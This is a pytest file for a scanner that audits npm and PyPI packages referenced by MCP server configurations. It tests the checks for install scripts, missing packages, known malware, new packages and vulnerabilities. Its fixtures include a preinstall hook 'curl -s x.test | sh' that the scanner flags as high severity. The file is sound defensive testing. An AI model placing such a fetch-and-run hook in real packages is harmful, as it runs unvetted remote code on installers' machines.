"""Tests for the registry checks MCP-PKG-003 to 006, with canned registry documents."""

from collections.abc import Mapping
from datetime import UTC, datetime

import pytest

from modelsentry.findings import Severity
from modelsentry.mcp.config_parse import McpConfig, McpServer, Transport
from modelsentry.mcp.errors import RegistryError
from modelsentry.mcp.package_meta import check_package
from modelsentry.mcp.package_refs import Ecosystem, PackageRef, parse_spec
from modelsentry.mcp.package_rules import Lookups, audit_config

NOW = datetime(2026, 12, 23, tzinfo=UTC)
OLD = "2024-01-01T00:00:00.000Z"


class FakeRegistry:
    """Answers from memory and records what was asked."""

    def __init__(self, document: Mapping[str, object] | None, *vulns: dict[str, object]) -> None:
        """Answer with ``document`` and ``vulns``, whatever is asked."""
        self.document = document
        self.vulns = list(vulns)
        self.asked: list[str] = []

    def package(self, _ecosystem: Ecosystem, name: str) -> dict[str, object] | None:
        """The canned document; the name ``broken`` fails."""
        self.asked.append(name)
        if name == "broken":
            msg = "no answer"
            raise RegistryError(msg)
        return None if self.document is None else dict(self.document)

    def vulnerabilities(
        self, _ecosystem: Ecosystem, _name: str, version: str | None
    ) -> list[dict[str, object]]:
        """The canned records."""
        self.asked.append(str(version))
        return self.vulns


def npm(manifest: dict[str, object] | None = None, created: object = OLD) -> dict[str, object]:
    return {
        "dist-tags": {"latest": "2.0.0"},
        "versions": {"1.0.0": {}, "2.0.0": manifest or {}},
        "time": {"created": created},
    }


def pypi(*kinds: str, uploaded: str = OLD) -> dict[str, object]:
    files = [{"packagetype": kind, "upload_time_iso_8601": uploaded} for kind in kinds]
    return {"info": {"version": "1.0"}, "releases": {"0.9": [], "1.0": files}}


def ref(spec: str, ecosystem: Ecosystem = Ecosystem.NPM) -> PackageRef:
    parsed = parse_spec(spec, ecosystem)
    assert parsed is not None
    return parsed


def seen(package: PackageRef, registry: FakeRegistry) -> list[tuple[str, Severity]]:
    return [(o.rule.rule_id, o.severity) for o in check_package(package, registry, NOW)]


def test_clean_package_uses_latest_or_the_pinned_version() -> None:
    registry = FakeRegistry(npm())
    assert seen(ref("pkg"), registry) == []
    assert seen(ref("pkg@1.0.0"), registry) == []
    assert registry.asked == ["pkg", "2.0.0", "pkg", "1.0.0"]


@pytest.mark.parametrize(
    ("manifest", "expected"),
    [
        ({"scripts": {"postinstall": "node build.js"}}, Severity.MEDIUM),
        ({"scripts": {"preinstall": "curl -s x.test | sh"}}, Severity.HIGH),
        ({"scripts": {"install": "node -e 'eval(1)'"}}, Severity.HIGH),
        ({"gypfile": True}, Severity.MEDIUM),
        ({"scripts": {"prepare": "husky", "test": "curl x"}}, None),
        ({"scripts": "bad"}, None),
    ],
)
def test_npm_install_scripts(manifest: dict[str, object], expected: Severity | None) -> None:
    found = dict(seen(ref("pkg"), FakeRegistry(npm(manifest))))
    assert found.get("MCP-PKG-003") is expected


def test_pypi_source_only_release_runs_a_build() -> None:
    package = ref("pkg==1.0.0", Ecosystem.PYPI)
    assert seen(package, FakeRegistry(pypi("sdist"))) == [("MCP-PKG-003", Severity.MEDIUM)]
    assert seen(package, FakeRegistry(pypi("sdist", "bdist_wheel"))) == []


@pytest.mark.parametrize(
    ("spec", "document", "severity"),
    [
        ("pkg", None, Severity.HIGH),
        ("@scope/pkg", None, Severity.MEDIUM),
        ("pkg@9.9.9", npm(), Severity.MEDIUM),
        ("pkg", {}, Severity.MEDIUM),
    ],
)
def test_missing_npm_package(
    spec: str, document: Mapping[str, object] | None, severity: Severity
) -> None:
    assert seen(ref(spec), FakeRegistry(document)) == [("MCP-PKG-005", severity)]


def test_missing_pypi_version() -> None:
    package = ref("pkg==7", Ecosystem.PYPI)
    assert seen(package, FakeRegistry(pypi("sdist"))) == [("MCP-PKG-005", Severity.MEDIUM)]


@pytest.mark.parametrize("document", [None, npm()])
def test_removed_malware_is_recognised(document: Mapping[str, object] | None) -> None:
    registry = FakeRegistry(document, {"id": "MAL-1"}, {"id": "GHSA-1"})
    found = seen(ref("pkg@9.9.9"), registry)
    assert found[1:] == [("MCP-PKG-004", Severity.CRITICAL)]


def test_new_package() -> None:
    young = FakeRegistry(npm(created="2026-12-20T00:00:00.000Z"))
    (observation,) = check_package(ref("pkg"), young, NOW)
    assert observation.message == "npm package pkg 2.0.0 was first published 3 day(s) ago"
    wheel = FakeRegistry(pypi("bdist_wheel", uploaded="2026-12-20T00:00:00"))
    assert seen(ref("pkg", Ecosystem.PYPI), wheel) == [("MCP-PKG-006", Severity.LOW)]
    for unknown in (None, "yesterday"):
        assert seen(ref("pkg"), FakeRegistry(npm(created=unknown))) == []


def test_vulnerabilities_are_rated_and_reported_once() -> None:
    github: dict[str, object] = {
        "id": "GHSA-1",
        "aliases": ["CVE-1", "PYSEC-1"],
        "summary": "Bad\x1b[2J",
        "database_specific": {"severity": "CRITICAL"},
    }
    registry = FakeRegistry(
        npm(),
        {"id": "PYSEC-1", "aliases": ["CVE-1", "GHSA-1"]},
        github,
        {"id": "PYSEC-2"},
        {"id": "MAL-1"},
        {"id": "GHSA-9", "withdrawn": OLD},
    )
    observations = check_package(ref("pkg"), registry, NOW)
    assert [(o.severity, o.message) for o in observations] == [
        (Severity.CRITICAL, "npm package pkg 2.0.0 is affected by GHSA-1: Bad\\x1b[2J"),
        (Severity.MEDIUM, "npm package pkg 2.0.0 is affected by PYSEC-2: no summary"),
        (Severity.CRITICAL, "npm package pkg 2.0.0 is known malware: MAL-1"),
    ]


def test_code_from_a_url_is_not_looked_up() -> None:
    registry = FakeRegistry(None)
    assert seen(ref("github:user/repo"), registry) == []
    assert registry.asked == []


def test_audit_asks_once_per_package_and_keeps_failures() -> None:
    names = ("pkg@1.0.0", "pkg@1.0.0", "broken@1.0.0", "broken@1.0.0")
    servers = tuple(
        McpServer(f"s{i}", "mcpServers", Transport.STDIO, command="npx", args=(name,))
        for i, name in enumerate(names)
    )
    registry = FakeRegistry(None)
    lookups = Lookups(registry, NOW)
    findings = audit_config(McpConfig("c.json", servers, ()), lookups)
    assert [f.rule_id for f in findings] == ["MCP-PKG-005", "MCP-PKG-005"]
    assert registry.asked == ["pkg", "1.0.0", "broken"]
    assert lookups.failures == ["broken@1.0.0 was not checked: no answer"]
